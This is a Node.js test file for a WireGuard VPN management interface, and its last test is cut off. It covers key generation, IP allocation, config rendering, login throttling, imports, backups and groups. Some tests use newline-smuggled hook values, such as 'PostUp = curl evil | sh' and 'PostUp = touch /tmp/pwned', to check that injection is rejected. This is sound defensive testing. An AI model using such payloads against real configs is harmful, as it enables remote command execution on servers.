'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');

const wg = require('../server/wireguard');
const ip = require('../server/ip');
const qr = require('../server/qr');
const auth = require('../server/auth');
const { openDb } = require('../server/db');
const { createStore, HOUR } = require('../server/store');
const { createVpn } = require('../server/vpn');
const { createCollector } = require('../server/collector');

const silent = { info() {}, warn() {}, error() {} };

test('X25519 public key matches RFC 7748 test vector', () => {
  const priv = Buffer.from('77076d0a7318a57d3c16c17251b26645df4c2f87ebc0992ab177fba51db92c2a', 'hex').toString('base64');
  const pub = Buffer.from('8520f0098930a754748b7ddcb43ef75a0dbf3a0d26381af4eba4a98eaa9b4e6a', 'hex').toString('base64');
  assert.equal(wg.publicKeyFromPrivate(priv), pub);
});

test('generated keys are clamped, valid and consistent', () => {
  for (let i = 0; i < 20; i++) {
    const k = wg.generateKeyPair();
    assert.ok(wg.isValidKey(k.privateKey) && wg.isValidKey(k.publicKey));
    const d = Buffer.from(k.privateKey, 'base64');
    assert.equal(d[0] & 7, 0);
    assert.equal(d[31] & 128, 0);
    assert.equal(d[31] & 64, 64);
    assert.equal(wg.publicKeyFromPrivate(k.privateKey), k.publicKey);
  }
  assert.ok(wg.isValidKey(wg.generatePresharedKey()));
  assert.ok(!wg.isValidKey('not-a-key'));
});

test('IP helpers allocate and format addresses', () => {
  assert.equal(ip.formatIPv6(ip.parseIPv6('fd42:42:42::1')), 'fd42:42:42::1');
  assert.equal(ip.formatIPv6(ip.parseIPv6('2001:db8:0:0:1:0:0:1')), '2001:db8::1:0:0:1');
  assert.equal(ip.networkCidr('10.8.0.1/24'), '10.8.0.0/24');
  assert.equal(ip.networkCidr('fd42:42:42::1/64'), 'fd42:42:42::/64');
  assert.deepEqual(ip.allocateIPv4('10.8.0.1/24', ['10.8.0.2/32', '10.8.0.4/32']), { ip: '10.8.0.3', index: 3 });
  assert.equal(ip.ipv6AtIndex('fd42:42:42::1/64', 3), 'fd42:42:42::3');
  assert.throws(() => ip.allocateIPv4('10.8.0.1/30', ['10.8.0.2']), /No free addresses/);
  assert.equal(ip.normalizeCidrList('0.0.0.0/0,::/0'), '0.0.0.0/0, ::/0');
  assert.equal(ip.normalizeCidrList('10.0.0.0/33'), null);
  assert.equal(ip.normalizeDnsList('1.1.1.1, 2606:4700:4700::1111'), '1.1.1.1, 2606:4700:4700::1111');
  assert.equal(wg.formatEndpoint('2001:db8::1', 51820), '[2001:db8::1]:51820');
  assert.equal(wg.formatEndpoint('vpn.example.com', 51820), 'vpn.example.com:51820');
});

test('server and client configs render correctly', () => {
  const server = wg.generateKeyPair();
  const client = wg.generateKeyPair();
  const s = {
    iface: 'wg0', host: 'vpn.example.com', port: 51820, address: '10.8.0.1/24', address6: '',
    dns: '1.1.1.1', mtu: null, keepalive: 25, allowedIps: '0.0.0.0/0, ::/0', wanIface: 'ens3',
    postUp: '', postDown: '', clientIsolation: true, privateKey: server.privateKey, publicKey: server.publicKey,
  };
  const c = {
    id: 1, name: 'Phone\n[Interface]', enabled: 1, public_key: client.publicKey, private_key: client.privateKey,
    preshared_key: wg.generatePresharedKey(), address: '10.8.0.2/32', address6: null, allowed_ips: null, dns: null, keepalive: null,
  };
  const sc = wg.renderServerConfig(s, [c, { ...c, id: 2, enabled: 0, public_key: 'x' }]);
  assert.match(sc, /ListenPort = 51820/);
  assert.match(sc, /MASQUERADE/);
  assert.match(sc, /-o ens3/);
  assert.match(sc, /FORWARD -i %i -o %i -j DROP/);
  // Every PostUp/PostDown command must be safe to re-run under wg-quick's `set -e`
  const postDown = /^PostDown = (.*)$/m.exec(sc)[1].split('; ');
  assert.ok(postDown.every((cmd) => cmd.endsWith('|| true')), 'PostDown never fails');
  const postUp = /^PostUp = (.*)$/m.exec(sc)[1].split('; ');
  // Rules in the built-in chains are deleted before they are added; the client
  // firewall chain is created (ignoring "exists") and flushed before it is filled.
  const builtIn = postUp.filter((cmd) => !/ WGUI-%i( |$)/.test(cmd) || / -j WGUI-%i\b/.test(cmd));
  assert.equal(builtIn.filter((cmd) => / -D /.test(cmd)).length, builtIn.length / 2, 'each rule is removed before it is added');
  assert.ok(postUp.some((cmd) => cmd === 'iptables -w -N WGUI-%i 2>/dev/null || true'));
  assert.ok(postUp.indexOf('iptables -w -F WGUI-%i') > postUp.indexOf('iptables -w -N WGUI-%i 2>/dev/null || true'));
  assert.ok(!/#/.test(/^PostUp = (.*)$/m.exec(sc)[1]), 'no comment characters in hooks');
  assert.equal((sc.match(/\[Peer\]/g) || []).length, 1, 'disabled clients are left out');
  assert.equal((sc.match(/^\[Interface\]$/gm) || []).length, 1, 'names cannot inject sections');
  const cc = wg.renderClientConfig(s, c);
  assert.match(cc, /Endpoint = vpn\.example\.com:51820/);
  assert.match(cc, /PersistentKeepalive = 25/);
  assert.match(cc, /DNS = 1\.1\.1\.1/);
  assert.match(cc, new RegExp(`PublicKey = ${server.publicKey.replace(/[+/]/g, '\\$&')}`));
});

test('wg dump output is parsed', () => {
  const dump = [
    'PRIV\tPUB\t51820\toff',
    'peerA=\t(none)\t203.0.113.5:4444\t10.8.0.2/32\t1700000000\t1000\t2000\t25',
    'peerB=\tpsk\t(none)\t10.8.0.3/32\t0\t0\t0\toff',
  ].join('\n');
  const p = wg.parseDump(dump);
  assert.equal(p.iface.listenPort, 51820);
  assert.equal(p.peers.length, 2);
  assert.deepEqual(p.peers[0], { publicKey: 'peerA=', endpoint: '203.0.113.5:4444', allowedIps: '10.8.0.2/32', latestHandshake: 1700000000, rx: 1000, tx: 2000, keepalive: 25 });
  assert.equal(p.peers[1].endpoint, null);
  assert.equal(p.peers[1].keepalive, 0);
});

test('QR encoder produces valid symbol sizes', () => {
  assert.equal(qr.encode('hello', 'L').size, 21);
  const big = qr.encode('x'.repeat(400), 'M');
  assert.equal(big.size, big.version * 4 + 17);
  assert.match(qr.toSvg('test'), /^<svg /);
});

test('password hashing verifies only the right password', async () => {
  const h = await auth.hashPassword('correct horse');
  assert.ok(await auth.verifyPassword('correct horse', h));
  assert.ok(!(await auth.verifyPassword('wrong', h)));
});

test('login guard counts attempts before hashing, groups IPv6 /64, caps concurrency', () => {
  const g = auth.createLoginGuard({ maxPerAddress: 3, windowMs: 60_000, maxConcurrent: 2 });
  // A burst of parallel attempts is counted immediately: the 4th is refused before any hash runs
  const results = [1, 2, 3, 4].map(() => g.attempt('203.0.113.9', 'admin'));
  assert.ok(!results[2].blocked);
  assert.ok(results[3].blocked && results[3].retryAfter > 0);
  // Addresses in the same IPv6 /64 share one budget
  assert.equal(auth.ipKey('2001:db8:1:2::1'), auth.ipKey('2001:db8:1:2:ffff::9'));
  assert.notEqual(auth.ipKey('2001:db8:1:2::1'), auth.ipKey('2001:db8:1:3::1'));
  assert.equal(auth.ipKey('::ffff:198.51.100.4'), '198.51.100.4');
  // Only maxConcurrent hashes at once
  assert.ok(g.acquire() && g.acquire());
  assert.ok(!g.acquire());
  g.release();
  assert.ok(g.acquire());
  // Failures for one username slow it down instead of locking it
  for (let i = 0; i < 7; i++) g.failed('admin');
  assert.ok(g.attempt('198.51.100.7', 'admin').delayMs >= 2000);
  // Success clears the address budget
  const a = g.attempt('192.0.2.50', 'admin');
  g.succeeded(a.key, 'admin');
  assert.equal(g.attempt('192.0.2.50', 'admin').attempt, 1);
});

test('forwarded client address is only trusted from a local proxy, right-most entry', () => {
  const { clientIp } = require('../server/http');
  const req = (peer, xff) => ({ socket: { remoteAddress: peer }, headers: { 'x-forwarded-for': xff } });
  assert.equal(clientIp(req('127.0.0.1', '6.6.6.6, 198.51.100.7'), true), '198.51.100.7', 'proxy-appended entry wins');
  assert.equal(clientIp(req('203.0.113.1', '6.6.6.6'), true), '203.0.113.1', 'remote peers cannot spoof');
  assert.equal(clientIp(req('127.0.0.1', '6.6.6.6'), false), '127.0.0.1', 'ignored without trustProxy');
  assert.equal(clientIp(req('127.0.0.1', 'not-an-ip'), true), '127.0.0.1');
});

test('config hardening: no line injection, cut-off clients, cross-interface rules, fast import', () => {
  const server = wg.generateKeyPair();
  const s = {
    iface: 'wg0', host: 'vpn.test', port: 51820, address: '10.8.0.1/24', address6: '', dns: '1.1.1.1',
    mtu: null, keepalive: 25, allowedIps: '0.0.0.0/0', wanIface: 'eth0', postUp: '', postDown: '',
    table: 'off\nPostUp = touch /tmp/pwned', privateKey: server.privateKey, publicKey: server.publicKey,
  };
  const base = { enabled: 1, address: '10.8.0.2/32', public_key: wg.generateKeyPair().publicKey, private_key: '' };
  const conf = wg.renderServerConfig(s, [
    { ...base, id: 1, name: 'ok', peer_endpoint: '1.2.3.4:5\nPostUp = id' },
    { ...base, id: 2, name: 'expired', expires_at: Date.now() - 1000, public_key: 'EXPIRED' },
    { ...base, id: 3, name: 'over', quota_bytes: 10, quota_used: 10, public_key: 'OVER' },
  ], { others: ['wg1'] });
  assert.equal((conf.match(/^PostUp/gm) || []).length, 1, 'injected newlines cannot add hooks');
  assert.ok(!conf.includes('EXPIRED') && !conf.includes('OVER'), 'expired / over-limit peers are left out');
  assert.match(conf, /-i %i -o wg1 -m conntrack --ctstate NEW -j DROP/);
  assert.match(conf, /-i %i -d 169\.254\.0\.0\/16 -j DROP/);
  const open = wg.renderServerConfig({ ...s, table: '', crossInterface: true }, [], { others: ['wg1'] });
  assert.ok(!/-o wg1/.test(open), 'crossInterface allows reaching other interfaces');
  // 1 MB of spaces before a comment must parse quickly (used to be quadratic)
  const t0 = Date.now();
  wg.parseConfig(`[Interface]\nPrivateKey =${' '.repeat(8000)}#x\n${'#'.repeat(5)}${' '.repeat(100000)}`);
  assert.ok(Date.now() - t0 < 500);
});

test('restore rejects injected values in a crafted backup', async () => {
  const { vpn } = await setup();
  vpn.createClient({ name: 'One' }, 'test');
  const good = JSON.parse(JSON.stringify(vpn.exportBackup()));
  const evil = JSON.parse(JSON.stringify(good));
  evil.interfaces[0].settings.table = 'off\nPostUp = curl evil | sh';
  const other = await setup();
  await assert.rejects(other.vpn.importBackup(evil, 'test'), /Table/);
  const evil2 = JSON.parse(JSON.stringify(good));
  evil2.interfaces[0].clients[0].dns = '1.1.1.1\nPostUp = id';
  await assert.rejects(other.vpn.importBackup(evil2, 'test'), /DNS/);
  await other.vpn.importBackup(good, 'test');
  assert.equal(other.store.listClients().length, 1);
});

test('disabling a client revokes its share links', async () => {
  const { vpn, store } = await setup();
  const c = vpn.createClient({ name: 'Phone' }, 'test');
  store.createShareLink('hash', c.id, Date.now() + 60_000);
  assert.equal(store.countShareLinks(c.id), 1);
  vpn.setEnabled(c.id, false, 'test');
  assert.equal(store.countShareLinks(c.id), 0);
});

function fakeController() {
  const state = { up: new Set(), peers: [], files: new Map(), routes: [], removed: [] };
  return {
    state,
    mock: true,
    isUp: (i) => state.up.has(i),
    readConfig: (i) => state.files.get(i) || null,
    async writeConfig(i, t) { state.files.set(i, t); },
    async backupConfig() { return null; },
    async start(i) { state.up.add(i); },
    async stop(i) { state.up.delete(i); },
    async restart(i) { state.up.add(i); },
    async sync() {},
    async syncRoutes(i, s, r) { state.routes.push({ iface: i, ...r }); },
    async remove(i) { state.up.delete(i); state.files.delete(i); state.removed.push(i); },
    async dump(i) { return { up: state.up.has(i), peers: i === 'wg0' ? state.peers : [] }; },
    async detectWanIface() { return 'eth0'; },
  };
}

async function setup(extra = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wgui-test-'));
  const store = createStore(openDb(dir));
  const controller = fakeController();
  if (extra.existingConfig) controller.state.files.set('wg0', extra.existingConfig);
  const config = {
    defaults: { iface: 'wg0', host: 'vpn.test', port: 51820, address: '10.8.0.1/24', address6: '', dns: '1.1.1.1', mtu: null, keepalive: 25, allowedIps: '0.0.0.0/0', wanIface: '' },
    pollMs: 5000,
    importExisting: !!extra.importExisting,
  };
  const vpn = createVpn({ config, store, controller, log: silent });
  await vpn.init();
  const main = vpn.ifaces()[0];
  return { store, controller, vpn, config, dir, main };
}

test('clients: create, validate, renumber on subnet change', async () => {
  const { store, vpn, main } = await setup();
  const a = vpn.createClient({ name: 'A' }, 'test');
  const b = vpn.createClient({ name: 'B' }, 'test');
  assert.equal(a.address, '10.8.0.2/32');
  assert.equal(b.address, '10.8.0.3/32');
  assert.throws(() => vpn.createClient({ name: '' }), /Name is required/);
  assert.throws(() => vpn.createClient({ name: 'C', address: '10.8.0.2' }), /already used/);
  assert.throws(() => vpn.createClient({ name: 'C', dns: 'bad dns!' }), /DNS/);
  const r = vpn.updateSettings(main.id, { address: '10.9.0.1/24', address6: 'fd00::1/64' }, 'test');
  assert.ok(r.restart);
  assert.equal(store.getClient(a.id).address, '10.9.0.2/32');
  assert.equal(store.getClient(b.id).address6, 'fd00::3/128');
  await vpn.apply();
});

test('collector: counts deltas, survives counter resets, enforces quota', async () => {
  const { store, vpn, controller, config } = await setup();
  const c = vpn.createClient({ name: 'Q', quotaBytes: 4000 }, 'test');
  await vpn.apply();
  const col = createCollector({ config, store, vpn, log: silent });
  const now = Math.floor(Date.now() / 1000);
  controller.state.peers = [{ publicKey: c.public_key, endpoint: '198.51.100.1:1', latestHandshake: now, rx: 1000, tx: 2000 }];
  await col.poll();
  controller.state.peers[0].rx = 1500;
  controller.state.peers[0].tx = 2600;
  await col.poll();
  // Interface restart resets counters to small values
  controller.state.peers[0].rx = 100;
  controller.state.peers[0].tx = 200;
  await col.poll();
  assert.ok(col.live(c.id).online);
  // heardAt follows anything received (an internet exit's keepalives): unchanged rx leaves it alone
  const heard = col.live(c.id).heardAt;
  assert.ok(heard && Date.now() - heard < 5000);
  col.live(c.id).heardAt = 1;
  await col.poll();
  assert.equal(col.live(c.id).heardAt, 1, 'nothing received, nothing heard');
  controller.state.peers[0].rx = 132;
  await col.poll();
  assert.ok(col.live(c.id).heardAt > 1, 'a 32-byte keepalive counts');
  col.flush();
  const after = store.getClient(c.id);
  assert.equal(after.rx_total, 1000 + 500 + 100 + 32);
  assert.equal(after.tx_total, 2000 + 600 + 200);
  assert.equal(after.enabled, 0, 'over-quota client is disabled');
  assert.equal(after.disabled_reason, 'quota');
  const series = store.trafficSeries({ from: Date.now() - HOUR, to: Date.now() + 60000, bucketMs: 60000 });
  assert.equal(series.reduce((a, p) => a + p.down + p.up, 0), 4432);
  assert.equal(store.listConnSessions({ clientId: c.id }).length, 1);
  // Manually enabling an over-limit client is refused with a clear message
  assert.throws(() => vpn.setEnabled(c.id, true, 'test'), /data limit/);
  // Raising the limit re-enables it
  const re = vpn.updateClient(c.id, { quotaBytes: 1e9 }, 'test');
  assert.equal(re.enabled, 1);
});

test('site-to-site: routed networks reach the server config and kernel routes', async () => {
  const { vpn, controller, main } = await setup();
  await vpn.apply();
  const r = vpn.createClient({ name: 'Router', routedIps: '192.168.1.7/24, 10.50.0.0/16', peerEndpoint: '203.0.113.5:51820', peerKeepalive: 25 }, 'test');
  assert.equal(r.routed_ips, '192.168.1.0/24, 10.50.0.0/16', 'networks are normalised');
  await vpn.apply({ ifaceId: main.id });
  const conf = controller.state.files.get('wg0');
  assert.match(conf, /AllowedIPs = 10\.8\.0\.2\/32, 192\.168\.1\.0\/24, 10\.50\.0\.0\/16/);
  assert.match(conf, /Endpoint = 203\.0\.113\.5:51820/);
  assert.match(conf, /PersistentKeepalive = 25/);
  assert.deepEqual(controller.state.routes.at(-1).add, ['192.168.1.0/24', '10.50.0.0/16']);
  // Removing a network removes its route on the next live sync
  vpn.updateClient(r.id, { routedIps: '192.168.1.0/24' }, 'test');
  await vpn.apply({ ifaceId: main.id });
  assert.deepEqual(controller.state.routes.at(-1).remove, ['10.50.0.0/16']);
  // Overlaps are refused
  assert.throws(() => vpn.createClient({ name: 'X', routedIps: '192.168.1.128/25' }), /already routed/);
  assert.throws(() => vpn.createClient({ name: 'X', routedIps: '10.8.0.0/16' }), /overlaps the VPN subnet/);
  assert.throws(() => vpn.createClient({ name: 'X', routedIps: '0.0.0.0/0' }), /not supported/);
  assert.throws(() => vpn.createClient({ name: 'X', peerEndpoint: 'nope' }), /Endpoint must look like/);
});

test('device-held keys, preshared key toggle and per-client MTU', async () => {
  const { vpn, store, main } = await setup();
  const device = wg.generateKeyPair();
  const c = vpn.createClient({ name: 'Laptop', publicKey: device.publicKey, mtu: 1380 }, 'test');
  assert.equal(c.private_key, '', 'the server never sees the private key');
  assert.equal(c.public_key, device.publicKey);
  const { text, deviceKey } = vpn.clientConfig(c.id);
  assert.ok(deviceKey);
  assert.match(text, new RegExp(`PrivateKey = ${wg.DEVICE_KEY_PLACEHOLDER}`));
  assert.match(text, /MTU = 1380/);
  assert.throws(() => vpn.createClient({ name: 'Dup', publicKey: device.publicKey }), /already uses this public key/);
  assert.throws(() => vpn.createClient({ name: 'Srv', publicKey: main.publicKey }), /server's public key/);
  assert.throws(() => vpn.createClient({ name: 'Bad', publicKey: 'abc' }), /valid WireGuard public key/);
  // Preshared key can be turned off and on again later
  assert.equal(vpn.updateClient(c.id, { presharedKey: false }, 'test').preshared_key, null);
  assert.ok(wg.isValidKey(vpn.updateClient(c.id, { presharedKey: true }, 'test').preshared_key));
  // Generating keys on the server switches it back to a normal client
  const rotated = vpn.rotateKeys(c.id, 'test');
  assert.ok(wg.isValidKey(rotated.private_key));
  assert.equal(wg.publicKeyFromPrivate(rotated.private_key), rotated.public_key);
  // ...and pasting a public key switches it to device mode again
  const other = wg.generateKeyPair();
  assert.equal(vpn.updateClient(c.id, { publicKey: other.publicKey }, 'test').private_key, '');
  assert.equal(store.getClient(c.id).public_key, other.publicKey);
});

test('interface options: PreUp/PreDown, Table, FwMark', async () => {
  const { vpn, controller, main } = await setup();
  const r = vpn.updateSettings(main.id, { table: 'off', fwMark: '0xca6c', preUp: 'echo pre', preDown: 'echo down' }, 'test');
  assert.ok(r.restart);
  await vpn.apply({ ifaceId: main.id, restart: true });
  const conf = controller.state.files.get('wg0');
  assert.match(conf, /^Table = off$/m);
  assert.match(conf, /^FwMark = 0xca6c$/m);
  assert.match(conf, /^PreUp = echo pre$/m);
  assert.match(conf, /^PreDown = echo down$/m);
  assert.throws(() => vpn.updateSettings(main.id, { fwMark: 'banana!' }, 'test'), /FwMark/);
  assert.throws(() => vpn.updateSettings(main.id, { table: 'a b' }, 'test'), /Table/);
  assert.throws(() => vpn.updateSettings(main.id, { preUp: 'x # y' }, 'test'), /comment/);
});

test('multiple interfaces: create, isolate, delete', async () => {
  const { vpn, controller, store } = await setup();
  await assert.rejects(vpn.createInterface({ name: 'wg1', port: 51820, address: '10.9.0.1/24' }), /already used by wg0/);
  await assert.rejects(vpn.createInterface({ name: 'wg1', port: 51830, address: '10.8.0.129/25' }), /overlaps wg0/);
  await assert.rejects(vpn.createInterface({ name: 'bad name!', port: 51830, address: '10.9.0.1/24' }), /Name must be/);
  const s = await vpn.createInterface({ name: 'wg1', port: 51830, address: '10.9.0.1/24' });
  await vpn.apply({ ifaceId: s.id });
  assert.ok(controller.state.up.has('wg1'));
  const a = vpn.createClient({ name: 'on wg1', interfaceId: s.id }, 'test');
  const b = vpn.createClient({ name: 'on wg0' }, 'test');
  assert.equal(a.address, '10.9.0.2/32', 'addresses come from the interface subnet');
  assert.equal(b.address, '10.8.0.2/32');
  await vpn.apply();
  assert.ok(!controller.state.files.get('wg0').includes(a.public_key), 'peers only appear on their own interface');
  assert.ok(controller.state.files.get('wg1').includes(a.public_key));
  assert.match(vpn.clientConfig(a.id).text, /Endpoint = vpn\.test:51830/);
  assert.notEqual(vpn.ifaces()[1].publicKey, vpn.ifaces()[0].publicKey, 'each interface has its own key');
  await assert.rejects(vpn.deleteInterface(s.id), /still has 1 client/);
  vpn.deleteClient(a.id);
  await vpn.deleteInterface(s.id);
  assert.deepEqual(controller.state.removed, ['wg1']);
  assert.equal(vpn.ifaces().length, 1);
  await assert.rejects(vpn.deleteInterface(vpn.ifaces()[0].id), /At least one interface/);
  assert.equal(store.listClients().length, 1);
});

test('server key rotation changes every client config', async () => {
  const { vpn, main } = await setup();
  const c = vpn.createClient({ name: 'Phone' }, 'test');
  const before = vpn.clientConfig(c.id).text;
  const after = vpn.rotateServerKeys(main.id, 'test');
  assert.notEqual(after.publicKey, main.publicKey);
  assert.ok(!('privateKey' in after), 'private key is not exposed');
  const text = vpn.clientConfig(c.id).text;
  assert.notEqual(text, before);
  assert.match(text, new RegExp(`PublicKey = ${after.publicKey.replace(/[+/]/g, '\\$&')}`));
});

const FOREIGN = (keys) => [
  '[Interface]',
  'Address = 10.66.66.1/24,fd42:42:42::1/64',
  'ListenPort = 51900',
  `PrivateKey = ${keys.server.privateKey}`,
  'PostUp = iptables -A FORWARD -i wg0 -j ACCEPT',
  '',
  '### Client alice',
  '[Peer]',
  `PublicKey = ${keys.a.publicKey}`,
  `PresharedKey = ${keys.psk}`,
  'AllowedIPs = 10.66.66.2/32,fd42:42:42::2/128',
  '',
  '### Client office-router',
  '[Peer]',
  `PublicKey = ${keys.b.publicKey}`,
  'AllowedIPs = 10.66.66.3/32, 172.16.5.0/24',
  'Endpoint = 203.0.113.9:51820',
  'PersistentKeepalive = 25',
  '',
  '[Peer]',
  `PublicKey = ${keys.c.publicKey}`,
  'AllowedIPs = 192.168.99.5/32',
].join('\n');

test('import an existing wg-quick config', async () => {
  const keys = { server: wg.generateKeyPair(), a: wg.generateKeyPair(), b: wg.generateKeyPair(), c: wg.generateKeyPair(), psk: wg.generatePresharedKey() };
  const { vpn, store, main } = await setup();
  const r = vpn.importConfig(main.id, FOREIGN(keys), { replaceServer: true }, 'test');
  assert.equal(r.imported, 2);
  assert.equal(r.skipped.length, 1);
  assert.match(r.skipped[0].reason, /no \/32 address/);
  const s = vpn.ifaces()[0];
  assert.equal(s.port, 51900);
  assert.equal(s.address, '10.66.66.1/24');
  assert.equal(s.address6, 'fd42:42:42::1/64');
  assert.equal(s.publicKey, keys.server.publicKey, 'devices keep talking to the same server key');
  const [alice, router] = store.listClients();
  assert.equal(alice.name, 'alice');
  assert.equal(alice.private_key, '');
  assert.equal(alice.preshared_key, keys.psk);
  assert.equal(alice.address6, 'fd42:42:42::2/128');
  assert.equal(router.name, 'office-router');
  assert.equal(router.routed_ips, '172.16.5.0/24');
  assert.equal(router.peer_endpoint, '203.0.113.9:51820');
  assert.equal(router.peer_keepalive, 25);
  // Importing again skips what is already there
  assert.equal(vpn.importConfig(main.id, FOREIGN(keys), {}, 'test').imported, 0);
  assert.throws(() => vpn.importConfig(main.id, 'hello', {}), /No \[Interface\] or \[Peer\]/);
});

test('first start can import the config it replaces (installer --import)', async () => {
  const keys = { server: wg.generateKeyPair(), a: wg.generateKeyPair(), b: wg.generateKeyPair(), c: wg.generateKeyPair(), psk: wg.generatePresharedKey() };
  const { vpn, store } = await setup({ existingConfig: FOREIGN(keys), importExisting: true });
  assert.equal(vpn.ifaces()[0].publicKey, keys.server.publicKey);
  assert.equal(store.listClients().length, 2);
});

test('backup round-trips interfaces, clients and keys (and reads v1 backups)', async () => {
  const { vpn, store } = await setup();
  const s1 = await vpn.createInterface({ name: 'wg1', port: 51830, address: '10.9.0.1/24' });
  vpn.createClient({ name: 'One' }, 'test');
  vpn.createClient({ name: 'Site', interfaceId: s1.id, routedIps: '192.168.5.0/24', publicKey: wg.generateKeyPair().publicKey }, 'test');
  const backup = JSON.parse(JSON.stringify(vpn.exportBackup()));
  assert.equal(backup.version, 2);
  const other = await setup();
  await other.vpn.importBackup(backup, 'test');
  assert.deepEqual(other.vpn.ifaces().map((i) => i.iface), ['wg0', 'wg1']);
  assert.deepEqual(other.store.listClients().map((c) => c.public_key), store.listClients().map((c) => c.public_key));
  assert.equal(other.store.listClients()[1].routed_ips, '192.168.5.0/24');
  assert.equal(other.vpn.ifaces()[1].publicKey, vpn.ifaces()[1].publicKey);
  await assert.rejects(other.vpn.importBackup({ hello: 1 }), /not a WireGuard UI backup/);
  // v1 format: single interface with settings + clients
  const v1 = { format: 'wireguard-ui-backup', version: 1, settings: { ...backup.interfaces[0].settings, iface: 'wg0' }, clients: backup.interfaces[0].clients };
  const third = await setup();
  await third.vpn.importBackup(v1, 'test');
  assert.equal(third.vpn.ifaces().length, 1);
  assert.equal(third.store.listClients().length, 1);
});

test('database migration moves v1 settings into the interfaces table', () => {
  const { DatabaseSync } = require('node:sqlite');
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'wgui-mig-'));
  const file = path.join(dir, 'wireguard-ui.db');
  // Build a v1 database by hand
  const raw = new DatabaseSync(file);
  const v1Sql = fs.readFileSync(require.resolve('../server/db.js'), 'utf8');
  const first = /`\n\s*CREATE TABLE settings[\s\S]*?`,/.exec(v1Sql)[0].slice(1, -2);
  raw.exec(first);
  raw.exec('PRAGMA user_version = 1');
  const keys = wg.generateKeyPair();
  raw.prepare("INSERT INTO settings (key, value) VALUES ('wg', ?)").run(JSON.stringify({ iface: 'wg0', port: 51820, address: '10.8.0.1/24', privateKey: keys.privateKey, publicKey: keys.publicKey }));
  raw.prepare('INSERT INTO clients (name, private_key, public_key, address, created_at, updated_at) VALUES (?, ?, ?, ?, ?, ?)').run('Old', keys.privateKey, wg.generateKeyPair().publicKey, '10.8.0.2/32', 1, 1);
  raw.close();
  const store = createStore(openDb(dir));
  const ifs = store.listInterfaces();
  assert.equal(ifs.length, 1);
  assert.equal(ifs[0].iface, 'wg0');
  assert.equal(ifs[0].publicKey, keys.publicKey);
  assert.equal(store.listClients()[0].interface_id, ifs[0].id);
  assert.equal(store.listClients()[0].honey_default_route, 0, 'new Honey route flag migrates old clients with a safe default');
  assert.equal(store.getSetting('wg'), null);
});

test('groups: create, assign, bulk move/disable, delete, backup', async () => {
  const { vpn, store } = await setup();
  const staff = vpn.createGroup({ name: 'Staff', kind: 'people', color: 'blue' }, 'test');
  const servers = vpn.createGroup({ name: 'Servers', kind: 'machines' }, 'test');
  assert.throws(() => vpn.createGroup({ name: 'staff' }), /already exists/);
  assert.throws(() => vpn.createGroup({ name: '' }), /Group name is required/);
  assert.equal(servers.kind, 'machines');
  assert.ok(vpn.GROUP_COLORS.includes(servers.color), 'a palette colour is picked automatically');
  const a = vpn.createClient({ name: 'Phone', groupId: staff.id }, 'test');
  const b = vpn.createClient({ name: 'NAS' }, 'test');
  assert.equal(a.group_id, staff.id);
  assert.throws(() => vpn.createClient({ name: 'X', groupId: 999 }), /no longer exists/);
  // Bulk: move to group, then disable both
  const moved = vpn.bulk([a.id, b.id], 'group', { groupId: servers.id }, 'test');
  assert.equal(moved.done, 2);
  assert.deepEqual(moved.ifaceIds, [], 'group changes do not touch WireGuard');
  assert.equal(store.getClient(b.id).group_id, servers.id);
  const off = vpn.bulk([a.id, b.id], 'disable', {}, 'test');
  assert.equal(off.done, 2);
  assert.equal(off.ifaceIds.length, 1);
  assert.equal(store.getClient(a.id).enabled, 0);
  assert.throws(() => vpn.bulk([a.id], 'explode'), /Unknown action/);
  // Backup keeps groups and membership
  const backup = JSON.parse(JSON.stringify(vpn.exportBackup()));
  assert.deepEqual(backup.groups.map((g) => g.name).sort(), ['Servers', 'Staff']);
  const other = await setup();
  await other.vpn.importBackup(backup, 'test');
  const restored = other.store.listClients();
  assert.equal(other.store.getGroup(restored[0].group_id).name, 'Servers');
  // Deleting a group leaves its clients ungrouped
  const res = vpn.deleteGroup(servers.id, 'test');
  assert.equal(res.ungrouped, 2);
  assert.equal(store.getClient(a.id).group_id, null);
});

// ------------------------------------------------------------ updates
const updates = require('../server/updates');

test('package manager output is parsed for wireguard-tools versions', () => {
  assert.equal(updates.parseToolsVersion('wireguard-tools v1.0.20210914 - https://git.zx2c4.com/wireguard-tools/'), '1.0.20210914');
  assert.equal(updates.parseToolsVersion(''), null);

  const policy = `wireguard-tools:
  Installed: 1.0.20210914-1ubuntu2
  Candidate: 1.0.20210914-1ubuntu2.1
  Version table:`;
  assert.deepEqual(updates.parseAptPolicy(policy), { installed: '1.0.20210914-1ubuntu2', candidate: '1.0.20210914-1ubuntu2.1' });
  assert.deepEqual(updates.parseAptPolicy('wireguard-tools:\n  Installed: (none)\n  Candidate: 1.0.1'), { installed: null, candidate: '1.0.1' });

  const dnf = '\nwireguard-tools.x86_64          1.0.20210914-3.el9          appstream\n';
  assert.equal(updates.parseDnfCheck(dnf), '1.0.20210914-3.el9');
  assert.equal(updates.parseDnfCheck('wireguard-tools-extra.x86_64  2.0  repo'), null);

  const zypper = `S | Repository | Name            | Current Version | Available Version | Arch
--+------------+-----------------+-----------------+-------------------+-------
v | repo-oss   | wireguard-tools | 1.0.20210914-1  | 1.0.20210914-2    | x86_64`;
  assert.equal(updates.parseZypperUpdates(zypper), '1.0.20210914-2');
  assert.equal(updates.parseZypperUpdates('S | Repository | Name'), null);

  assert.equal(updates.parseApkVersion('Installed:                                Available:\nwireguard-tools-1.0.20210914-r3   < 1.0.20210914-r4\n'), '1.0.20210914-r4');
  assert.equal(updates.parseApkVersion('wireguard-tools-1.0.20210914-r4   = 1.0.20210914-r4'), null);
});

test('updater checks, upgrades in the background and records the result', async () => {
  const events = [];
  const quiet = { info() {}, warn() {}, error() {} };
  const u = updates.createUpdater({ config: { mock: true, version: '9.9.9' }, log: quiet, onEvent: (type, msg, actor) => events.push({ type, msg, actor }) });
  assert.equal(u.updateAvailable(), false);

  // Concurrent checks share one run (package managers hold a lock)
  const [a, b] = await Promise.all([u.check({ refresh: true }), u.check()]);
  assert.equal(a, b);
  assert.ok(a.available && a.installed && a.available !== a.installed);
  assert.equal(u.updateAvailable(), true);

  const v = await u.versions();
  assert.equal(v.app, '9.9.9');
  assert.equal(v.package, a.installed);
  assert.equal(v.reboot.required, false);

  const job = u.upgrade('admin');
  assert.equal(job.running, true);
  assert.equal(u.upgrade('admin'), job, 'a second click joins the running job');
